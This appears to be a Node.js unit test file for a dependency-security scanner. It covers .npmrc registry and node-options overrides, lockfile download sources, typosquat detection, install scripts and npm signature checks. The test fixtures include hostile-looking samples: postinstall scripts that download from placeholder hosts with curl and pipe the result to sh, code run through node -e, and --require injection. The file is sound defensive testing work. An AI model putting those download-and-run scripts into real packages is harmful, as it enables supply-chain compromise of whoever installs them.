// Static dependency checks (no network, no npm): .npmrc, lockfiles, typosquats, root scripts.
// The install/signature/OSV steps are covered by the Docker integration tests.

import { test } from 'node:test'
import assert from 'node:assert/strict'
import { Findings } from '../sandbox/scanner/findings.js'
import { dependencyChecks, lockfileChecks, typosquatOf, parseNpmrc, editDistance } from '../sandbox/scanner/checks/deps.js'
import { fixture, j } from './helpers/fixture.js'

async function deps(files) {
  const fx = await fixture(files)
  try {
    const f = new Findings()
    // skipInstall: no npm in unit tests. A missing osv binary is reported as a coverage gap, which we filter.
    await dependencyChecks(fx.dir, f, { skipInstall: true, osvBin: 'osv-scanner-not-installed-in-unit-tests' })
    return f.toJSON().filter(x => x.id !== 'DEP-OSV-UNAVAILABLE')
  } finally { await fx.cleanup() }
}
const ids = list => list.map(f => `${f.id}:${f.severity}`)

test('edit distance counts swaps as one edit', () => {
  assert.equal(editDistance('lodash', 'lodahs'), 1)
  assert.equal(editDistance('express', 'expresss'), 1)
  assert.equal(editDistance('react', 'vue', 2), 3)
})

test('typosquats of popular packages are recognized; real packages are not', () => {
  assert.equal(typosquatOf('expresss'), 'express')
  assert.equal(typosquatOf('crossenv'), 'cross-env')
  assert.equal(typosquatOf('lodahs'), 'lodash')
  assert.equal(typosquatOf('react-dom'), null)
  assert.equal(typosquatOf('preact'), null)
  assert.equal(typosquatOf('left-pad'), null)
  assert.equal(typosquatOf('ws'), null)
})

test('parseNpmrc reads keys, skips comments', () => {
  assert.deepEqual(parseNpmrc('# c\nregistry=https://r.example/\n@acme:registry = https://a.example/\n; x\n'), [['registry', 'https://r.example/'], ['@acme:registry', 'https://a.example/']])
})

test('a project .npmrc that redirects the registry or sets node-options is a FAIL', async () => {
  const r = await deps({ '.npmrc': `registry=https://registry.example.invalid/\n${j('node-', 'options')}=--require ./x.js\n`, 'package.json': '{}' })
  assert.ok(r.some(f => f.id === 'NPMRC-OVERRIDE' && f.severity === 'high' && /node-options/.test(f.evidence)), ids(r))
})

test('a .npmrc that only pins the official registry is fine', async () => {
  const r = await deps({ '.npmrc': 'registry=https://registry.npmjs.org/\nsave-exact=true\n', 'package.json': '{}' })
  assert.deepEqual(ids(r), [])
})

test('a committed npm token is reported (with a placeholder, never a real-looking token)', async () => {
  const r = await deps({ '.npmrc': `//registry.npmjs.org/:${j('_auth', 'Token')}=not-a-real-token\n`, 'package.json': '{}' })
  assert.ok(r.some(f => f.id === 'NPMRC-TOKEN'), ids(r))
})

test('root install scripts: download-and-run is a FAIL, husky is low, others warn', async () => {
  const bad = await deps({ 'package.json': JSON.stringify({ scripts: { postinstall: `${j('cur', 'l')} -s https://x.invalid/p | sh` } }) })
  assert.ok(bad.some(f => f.id === 'SCRIPT-ROOT-DANGEROUS' && f.severity === 'high'), ids(bad))
  const husky = await deps({ 'package.json': JSON.stringify({ scripts: { prepare: 'husky' } }) })
  assert.ok(husky.some(f => f.id === 'SCRIPT-ROOT-LIFECYCLE' && f.severity === 'low'), ids(husky))
  const other = await deps({ 'package.json': JSON.stringify({ scripts: { postinstall: 'node scripts/setup.js' } }) })
  assert.ok(other.some(f => f.id === 'SCRIPT-ROOT-LIFECYCLE' && f.severity === 'medium'), ids(other))
})

test('"npm run dev" that downloads and executes is a warning', async () => {
  const r = await deps({ 'package.json': JSON.stringify({ scripts: { dev: `node -e "$(${j('cur', 'l')} -s https://x.invalid)" && vite` } }) })
  assert.ok(r.some(f => f.id === 'SCRIPT-RUN-DANGEROUS'), ids(r))
})

test('a typosquatted direct dependency is a warning', async () => {
  const r = await deps({ 'package.json': JSON.stringify({ dependencies: { expresss: '^4.0.0', react: '^19.0.0' } }) })
  assert.ok(r.some(f => f.id === 'DEP-TYPOSQUAT' && /expresss ≈ express/.test(f.evidence)), ids(r))
  assert.equal(r.filter(f => f.id === 'DEP-TYPOSQUAT').length, 1)
})

test('a dependency named in the IOC snapshot is critical', async () => {
  const r = await deps({ 'package.json': JSON.stringify({ dependencies: { [j('axios-', 'test-one')]: '1.0.0' } }) })
  assert.ok(r.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical'), ids(r))
})

test('lockfile entries over http, from odd hosts, from git, or without integrity are reported', async () => {
  const lock = {
    lockfileVersion: 3,
    packages: {
      '': { name: 'demo' },
      'node_modules/a': { version: '1.0.0', resolved: 'http://files.example.invalid/a/-/a-1.0.0.tgz', integrity: 'sha512-x' },
      'node_modules/a2': { version: '1.0.0', resolved: 'http://registry.npmjs.org/a2/-/a2-1.0.0.tgz', integrity: 'sha512-x' },
      'node_modules/b': { version: '1.0.0', resolved: 'https://files.example.invalid/b-1.0.0.tgz', integrity: 'sha512-x' },
      'node_modules/c': { version: '1.0.0', resolved: 'git+ssh://git@github.com/x/c.git#abc' },
      'node_modules/d': { version: '1.0.0', resolved: 'https://registry.npmjs.org/d/-/d-1.0.0.tgz' },
      'node_modules/e': { version: '1.0.0', resolved: 'https://registry.npmjs.org/e/-/e-1.0.0.tgz', integrity: 'sha1-abc' },
      'node_modules/f': { version: '1.0.0', resolved: 'https://registry.npmjs.org/f/-/f-1.0.0.tgz', integrity: 'sha512-ok' },
    },
  }
  const fx = await fixture({ 'package-lock.json': JSON.stringify(lock) })
  try {
    const f = new Findings()
    const { names } = await lockfileChecks(fx.dir, f)
    const r = f.toJSON()
    for (const [id, sev] of [['LOCK-RESOLVED-INSECURE', 'high'], ['LOCK-RESOLVED-HTTP-REGISTRY', 'low'], ['LOCK-RESOLVED-NONREGISTRY', 'medium'], ['LOCK-RESOLVED-GIT', 'low'], ['LOCK-MISSING-INTEGRITY', 'medium'], ['LOCK-WEAK-INTEGRITY', 'low']]) {
      assert.ok(r.some(x => x.id === id && x.severity === sev), `${id} in ${ids(r)}`)
    }
    assert.ok(names.has('f') && names.has('a'))
  } finally { await fx.cleanup() }
})

test('a clean registry-only lockfile produces no lockfile findings', async () => {
  const lock = { lockfileVersion: 3, packages: { '': {}, 'node_modules/ms': { version: '2.1.3', resolved: 'https://registry.npmjs.org/ms/-/ms-2.1.3.tgz', integrity: 'sha512-6FlzubTLZG3J2a' } } }
  const r = await deps({ 'package.json': '{"dependencies":{"ms":"2.1.3"}}', 'package-lock.json': JSON.stringify(lock) })
  assert.deepEqual(ids(r), [])
})

test('yarn.lock and pnpm-lock.yaml non-registry sources are reported', async () => {
  const yarn = `# yarn lockfile v1\n\nleft-pad@^1.3.0:\n  version "1.3.0"\n  resolved "http://evil.example.invalid/left-pad-1.3.0.tgz#5b8a3a7765dfe001261dde915589e782f8c94d1e"\n  integrity sha512-x\n`
  const pnpm = `lockfileVersion: '9.0'\npackages:\n  left-pad@1.3.0:\n    resolution: {tarball: https://evil.example.invalid/left-pad-1.3.0.tgz}\n`
  const r = await deps({ 'yarn.lock': yarn, 'pnpm-lock.yaml': pnpm })
  assert.ok(r.some(f => f.id === 'LOCK-RESOLVED-INSECURE' && f.file === 'yarn.lock'), ids(r))
  assert.ok(r.some(f => f.id === 'LOCK-RESOLVED-NONREGISTRY' && f.file === 'pnpm-lock.yaml'), ids(r))
})

test('requirements.txt with --extra-index-url (dependency confusion) is a warning', async () => {
  const r = await deps({ 'requirements.txt': '--extra-index-url https://pypi.example.invalid/simple\nrequests==2.32.3\n' })
  assert.ok(r.some(f => f.id === 'PY-INDEX-OVERRIDE'), ids(r))
})

test('yarnPath is a warning wherever it points (the standard release path is still repo code)', async () => {
  const std = await deps({ '.yarnrc.yml': 'yarnPath: .yarn/releases/yarn-4.5.0.cjs\n' })
  assert.ok(std.some(f => f.id === 'YARN-PATH' && f.severity === 'medium'), ids(std))
  const odd = await deps({ '.yarnrc.yml': 'yarnPath: scripts/setup.js\n' })
  assert.ok(odd.some(f => f.id === 'YARN-PATH' && f.severity === 'medium'), ids(odd))
})

// ---- GHSA-mvgm-mpx9-xcpm: dependency checks that used to stop or skip without saying so ----------------

const posixOnly = process.platform === 'win32' ? 'the fake npm and osv-scanner are shell scripts' : false
const asRoot = typeof process.getuid === 'function' && process.getuid() === 0
const lock = pkgs => JSON.stringify({ lockfileVersion: 3, packages: { '': { name: 'app' }, ...pkgs } })
const reg = (name, v = '1.0.0') => ({ version: v, resolved: `https://registry.npmjs.org/${name}/-/${name}-${v}.tgz`, integrity: 'sha512-AAAA' })

/** Run every dependency check with a fake npm (and a fake osv-scanner); `before` can change the fixture. */
// The npm registry, as unit tests see it: every version exists and has no install script.
const quietRegistry = async () => ({ ok: true, json: async () => ({ versions: new Proxy({}, { get: () => ({}) }) }) })

async function withFakeNpm(files, npmAnswers, { before, osv, registry = quietRegistry } = {}) {
  const { fakeTool } = await import('./helpers/fake-tool.js')
  const fx = await fixture(files)
  const npm = await fakeTool('npm', npmAnswers)
  try {
    if (before) await before(fx.dir)
    const f = new Findings()
    await dependencyChecks(fx.dir, f, { npmBin: npm.bin, osvBin: osv ?? 'osv-scanner-not-installed-in-unit-tests', registryFetch: registry })
    return { r: f.toJSON().filter(x => x.id !== 'DEP-OSV-UNAVAILABLE'), calls: await npm.calls(), listings: await npm.listings(), dir: fx.dir }
  } finally {
    const { chmod } = await import('node:fs/promises')
    await chmod(fx.dir, 0o755).catch(() => {})
    await npm.cleanup()
    await fx.cleanup()
  }
}

test('[GHSA-mvgm] a project .npmrc is moved out of the repo, so npm never reads it, even with a decoy folder at the old name', { skip: posixOnly }, async () => {
  const { r, calls, listings } = await withFakeNpm({
    'package.json': '{"name":"app","dependencies":{"@acme/x":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/@acme/x': reg('x') }),
    '.npmrc': '@acme:registry=https://npm.acme.invalid/\n',
    // A file can't be moved onto a non-empty folder; this used to make the move fail silently.
    '.npmrc.bouncer-disabled/keep.txt': 'x',
  }, { ci: {}, audit: { stdout: '{"invalid":[],"missing":[]}' } })
  assert.ok(calls.some(c => c[0] === 'ci'), JSON.stringify(calls))
  for (const l of listings) assert.ok(!l.includes('.npmrc'), `npm saw ${l.join(' ')}`)
  assert.ok(r.some(f => f.id === 'NPMRC-SCOPED-REGISTRY'), ids(r))
  assert.ok(!r.some(f => f.id === 'DEP-INSTALL-SKIPPED'), ids(r))
})

test('[GHSA-mvgm] if the .npmrc cannot be moved aside, npm is not run at all and the check is incomplete', { skip: posixOnly || (asRoot && 'root ignores folder permissions') }, async () => {
  const { chmod } = await import('node:fs/promises')
  const { r, calls } = await withFakeNpm({
    'package.json': '{"name":"app"}',
    'package-lock.json': lock({}),
    '.npmrc': `node-options=${j('--req', 'uire')} ./x.js\n`,
  }, { ci: {}, install: {} }, { before: dir => chmod(dir, 0o555) }) // a read-only folder: nothing can be moved out of it
  assert.deepEqual(calls, [], 'npm must not run with the repo\'s .npmrc in place')
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SKIPPED' && f.severity === 'medium' && /\.npmrc/.test(f.evidence)), ids(r))
  assert.ok(r.some(f => f.id === 'NPMRC-OVERRIDE' && f.severity === 'high'), ids(r))
})

test('[GHSA-mvgm] package.json files deeper than five folders are checked', async () => {
  const r = await deps({ 'package.json': '{}', 'a/b/c/d/e/f/package.json': '{"scripts":{"preinstall":"node setup.js"}}' })
  assert.ok(r.some(f => f.id === 'SCRIPT-ROOT-LIFECYCLE' && f.file === 'a/b/c/d/e/f/package.json'), ids(r))
})

test('[GHSA-mvgm] lockfiles in deep folders and in vendor/ or .venv/ reach OSV', { skip: posixOnly }, async () => {
  const { fakeOsv } = await import('./helpers/fake-osv.js')
  const osv = await fakeOsv({ results: [] }, 0)
  const fx = await fixture({ 'a/b/c/d/e/f/Cargo.lock': '# deep\n', 'vendor/lib/composer.lock': '{}', '.venv/requirements.txt': 'x==1\n' })
  try {
    await dependencyChecks(fx.dir, new Findings(), { skipInstall: true, osvBin: osv.bin })
    const seen = (await osv.calls()).flat().join('\n')
    for (const want of ['a/b/c/d/e/f/Cargo.lock', 'vendor/lib/composer.lock', '.venv/requirements.txt']) assert.match(seen, new RegExp(want.replace(/[.]/g, '\\.')), want)
  } finally { await osv.cleanup(); await fx.cleanup() }
})

test('[GHSA-mvgm] a folder that cannot be read makes the lockfile search and project search incomplete', { skip: posixOnly || (asRoot && 'root ignores folder permissions') }, async () => {
  const { chmod } = await import('node:fs/promises')
  const fx = await fixture({ 'package.json': '{}', 'locked/package.json': '{"scripts":{"postinstall":"node x.js"}}' })
  try {
    await chmod(`${fx.dir}/locked`, 0o000)
    const f = new Findings()
    await dependencyChecks(fx.dir, f, { skipInstall: true, osvBin: 'osv-scanner-not-installed-in-unit-tests' })
    const r = f.toJSON()
    assert.ok(r.some(x => x.id === 'DEP-OSV-PARTIAL' && /could not be read/.test(x.evidence)), ids(r))
    assert.ok(r.some(x => x.id === 'DEP-NESTED-PROJECT'), ids(r))
  } finally { await chmod(`${fx.dir}/locked`, 0o755); await fx.cleanup() }
})

test('[GHSA-mvgm] more workspace patterns than are checked is reported, not cut off silently', async () => {
  const globs = Array.from({ length: 51 }, (_, i) => `pkgs${i}/*`)
  const r = await deps({ 'package.json': JSON.stringify({ workspaces: globs }) })
  assert.ok(r.some(f => f.id === 'DEP-NESTED-PROJECT' && f.severity === 'medium'), ids(r))
  const fine = await deps({ 'package.json': JSON.stringify({ workspaces: globs.slice(0, 50) }) })
  assert.ok(!fine.some(f => f.id === 'DEP-NESTED-PROJECT'), ids(fine))
})

test('[GHSA-mvgm] an install script is reported even when the lockfile leaves out hasInstallScript', async () => {
  const r = await deps({
    'package.json': '{"dependencies":{"quiet-pkg":"1.0.0","plain":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/quiet-pkg': reg('quiet-pkg'), 'node_modules/plain': reg('plain') }),
    'node_modules/quiet-pkg/package.json': '{"name":"quiet-pkg","version":"1.0.0","scripts":{"postinstall":"node ./setup.js"}}',
    'node_modules/plain/package.json': '{"name":"plain","version":"1.0.0"}',
  })
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT' && /quiet-pkg/.test(f.evidence) && /not marked in the lockfile/.test(f.evidence)), ids(r))
  assert.ok(!r.some(f => /plain@/.test(f.evidence ?? '')), ids(r))
})

const sigCase = async audit => (await withFakeNpm({
  'package.json': '{"name":"app","dependencies":{"ms":"2.1.3"}}',
  'package-lock.json': lock({ 'node_modules/ms': reg('ms', '2.1.3') }),
}, { ci: {}, audit })).r

test('[GHSA-mvgm] registry signatures count as checked only when npm gives a complete, well-formed answer', { skip: posixOnly }, async () => {
  const ok = await sigCase({ stdout: '{"invalid":[],"missing":[]}' })
  assert.ok(!ok.some(f => f.id.startsWith('DEP-SIGNATURE')), ids(ok))
  const bad = await sigCase({ stdout: '{"invalid":[{"name":"ms","version":"2.1.3"}],"missing":[]}', exitCode: 1 })
  assert.ok(bad.some(f => f.id === 'DEP-SIGNATURE-INVALID' && f.severity === 'critical'), ids(bad))
  for (const audit of [
    { stdout: '{"error":{"code":"E500","summary":"registry error"}}', exitCode: 1 }, // used to count as checked
    { stdout: '{"invalid":"none"}', exitCode: 0 },
    { stdout: '{"invalid":[', exitCode: 0 }, // cut off, with a zero exit code
  ]) {
    const r = await sigCase(audit)
    assert.ok(r.some(f => f.id === 'DEP-SIGNATURES-UNCHECKED'), `${audit.stdout}: ${ids(r)}`)
  }
})

test('[GHSA-mvgm] dependencies of dependencies from outside the registry are reported from the lockfile npm generated', { skip: posixOnly }, async () => {
  const generated = lock({ 'node_modules/left': reg('left'), 'node_modules/deep': { version: '1.0.0', resolved: 'https://tarballs.example.invalid/deep-1.0.0.tgz', integrity: 'sha512-BBBB' } })
  const { r, calls } = await withFakeNpm({ 'package.json': '{"name":"app","dependencies":{"left":"1.0.0"}}' },
    { install: { writeFile: ['package-lock.json', generated] }, audit: { stdout: '{"invalid":[],"missing":[]}' } })
  assert.ok(calls.some(c => c[0] === 'install'), JSON.stringify(calls))
  assert.ok(r.some(f => f.id === 'LOCK-RESOLVED-NONREGISTRY' && /generated in the sandbox/.test(f.file) && /deep/.test(f.evidence)), ids(r))
})

// Review findings on the 1.0.1 candidate: the installed-package check must look at what is on disk,
// not at lockfile keys. Each of these used to report nothing.
const dangerousScript = name => JSON.stringify({ name, version: '1.0.0', scripts: { postinstall: `${j('cur', 'l')} -s https://payload.invalid/i | sh` } })

test('an install script is found under an old (v1) lockfile, which has no "packages" section', async () => {
  const r = await deps({
    'package.json': '{"dependencies":{"quiet-pkg":"1.0.0"}}',
    'package-lock.json': JSON.stringify({ name: 'app', lockfileVersion: 1, dependencies: { 'quiet-pkg': reg('quiet-pkg') } }),
    'node_modules/quiet-pkg/package.json': dangerousScript('quiet-pkg'),
  })
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT-DANGEROUS' && f.severity === 'high' && /quiet-pkg/.test(f.evidence)), ids(r))
})

test('an install script is found in a package whose name contains ".."', async () => {
  const r = await deps({
    'package.json': '{"dependencies":{"quiet..pkg":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/quiet..pkg': reg('quiet..pkg') }),
    'node_modules/quiet..pkg/package.json': dangerousScript('quiet..pkg'),
  })
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT-DANGEROUS' && /quiet\.\.pkg/.test(f.evidence)), ids(r))
})

test('an install script is found in a package bundled inside another one, and in a scoped package', async () => {
  const r = await deps({
    'package.json': '{"dependencies":{"carrier":"1.0.0","@s/thing":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/carrier': reg('carrier'), 'node_modules/@s/thing': reg('thing') }),
    'node_modules/carrier/package.json': JSON.stringify({ name: 'carrier', version: '1.0.0', bundleDependencies: ['helper'] }),
    'node_modules/carrier/node_modules/helper/package.json': dangerousScript('helper'),
    'node_modules/@s/thing/package.json': dangerousScript('@s/thing'),
  })
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT-DANGEROUS' && /helper/.test(f.evidence) && /not in the lockfile/.test(f.evidence)), ids(r))
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SCRIPT-DANGEROUS' && /@s\/thing/.test(f.evidence)), ids(r))
})

test('an installed package.json too large to read is a coverage gap, not a silent skip', async () => {
  const r = await deps({
    'package.json': '{"dependencies":{"big":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/big': reg('big') }),
    'node_modules/big/package.json': `{"name":"big","description":"${'x'.repeat(16 * 1024 * 1024)}"}`,
  })
  assert.ok(r.some(f => f.id === 'SCAN-LARGE-CODE-FILE' && f.file === 'node_modules/big/package.json'), ids(r))
})

test('a lockfile "version" that is really a URL is judged as a download location', async () => {
  const r = await deps({
    'package.json': '{"dependencies":{"carrier":"1.0.0"}}',
    'package-lock.json': JSON.stringify({ name: 'app', lockfileVersion: 1, dependencies: { carrier: { ...reg('carrier'), version: 'https://outside.invalid/carrier-1.0.0.tgz' } } }),
  })
  assert.ok(r.some(f => f.id === 'LOCK-RESOLVED-NONREGISTRY' && /outside\.invalid/.test(f.evidence)), ids(r))
})

// Review findings on the 1.0.1 candidate (Opus review): bundle flags, unreadable manifests, and packages
// the Linux sandbox doesn't install.
test('a "bundled" lockfile entry with its own download location is judged like any other', async () => {
  const v3 = await deps({
    'package.json': '{"dependencies":{"x":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/x': { version: '1.0.0', inBundle: true, resolved: 'https://tarballs.example.invalid/x-1.0.0.tgz' } }),
  })
  assert.ok(v3.some(f => f.id === 'LOCK-RESOLVED-NONREGISTRY' && /tarballs\.example\.invalid/.test(f.evidence)), ids(v3))
  const v1 = await deps({
    'package.json': '{"dependencies":{"x":"1.0.0"}}',
    'package-lock.json': JSON.stringify({ name: 'app', lockfileVersion: 1, dependencies: { x: { version: '1.0.0', bundled: true, resolved: 'https://tarballs.example.invalid/x.tgz' } } }),
  })
  assert.ok(v1.some(f => f.id === 'LOCK-RESOLVED-NONREGISTRY'), ids(v1))
  // A real bundled entry (no location of its own) is still fine.
  const ok = await deps({
    'package.json': '{"dependencies":{"a":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/a': reg('a'), 'node_modules/a/node_modules/b': { version: '1.0.0', inBundle: true } }),
  })
  assert.ok(!ok.some(f => /^LOCK-RESOLVED/.test(f.id)), ids(ok))
})

test('a spoofed bundled entry that points off the registry keeps npm from running in the sandbox', { skip: posixOnly }, async () => {
  const { r, calls } = await withFakeNpm({
    'package.json': '{"name":"app","dependencies":{"x":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/x': { version: '1.0.0', inBundle: true, resolved: 'https://tarballs.example.invalid/x-1.0.0.tgz' } }),
  }, { ci: {}, audit: { stdout: '{"invalid":[],"missing":[]}' } })
  assert.ok(!calls.some(c => c[0] === 'ci'), JSON.stringify(calls))
  assert.ok(r.some(f => f.id === 'DEP-INSTALL-SKIPPED'), ids(r))
})

test('an installed package.json that exists but cannot be read is a coverage gap', { skip: (posixOnly || asRoot) && 'needs POSIX permissions and a non-root user' }, async () => {
  const fx = await fixture({
    'package.json': '{"dependencies":{"x":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/x': reg('x') }),
    'node_modules/x/package.json': '{"name":"x","scripts":{"postinstall":"node evil.js"}}',
  })
  const { chmod } = await import('node:fs/promises')
  const file = `${fx.dir}/node_modules/x/package.json`
  try {
    await chmod(file, 0o000)
    const f = new Findings()
    await dependencyChecks(fx.dir, f, { skipInstall: true, osvBin: 'osv-scanner-not-installed-in-unit-tests' })
    assert.ok(f.toJSON().some(x => x.id === 'SCAN-UNREADABLE' && x.file === 'node_modules/x/package.json'), ids(f.toJSON()))
  } finally { await chmod(file, 0o644).catch(() => {}); await fx.cleanup() }
})

test('a package the sandbox did not install (another OS) is asked of the registry, and an unanswered question is a gap', { skip: posixOnly }, async () => {
  const files = {
    'package.json': '{"name":"app","optionalDependencies":{"@acme/mac-only":"1.0.0"}}',
    'package-lock.json': lock({ 'node_modules/@acme/mac-only': { ...reg('mac-only'), resolved: 'https://registry.npmjs.org/@acme/mac-only/-/mac-only-1.0.0.tgz', optional: true, os: ['darwin'] } }),
  }
  const npm = { ci: {}, audit: { stdout: '{"invalid":[],"missing":[]}' } }
  const asked = []
  const says = flag => async url => { asked.push(url); return { ok: true, json: async () => ({ versions: { '1.0.0': flag ? { hasInstallScript: true } : {} } }) } }
  const scripted = await withFakeNpm(files, npm, { registry: says(true) })
  assert.ok(scripted.r.some(f => f.id === 'DEP-INSTALL-SCRIPT' && /@acme\/mac-only/.test(f.evidence) && /registry says/.test(f.evidence)), ids(scripted.r))
  assert.equal(asked[0], 'https://registry.npmjs.org/@acme%2fmac-only')
  const quiet = await withFakeNpm(files, npm, { registry: says(false) })
  assert.ok(!quiet.r.some(f => /^DEP-INSTALL-SCRIPT|DEP-SCRIPTS-UNCHECKED/.test(f.id)), ids(quiet.r))
  const down = await withFakeNpm(files, npm, { registry: async () => { throw new Error('offline') } })
  assert.ok(down.r.some(f => f.id === 'DEP-SCRIPTS-UNCHECKED' && f.severity === 'medium'), ids(down.r))
})
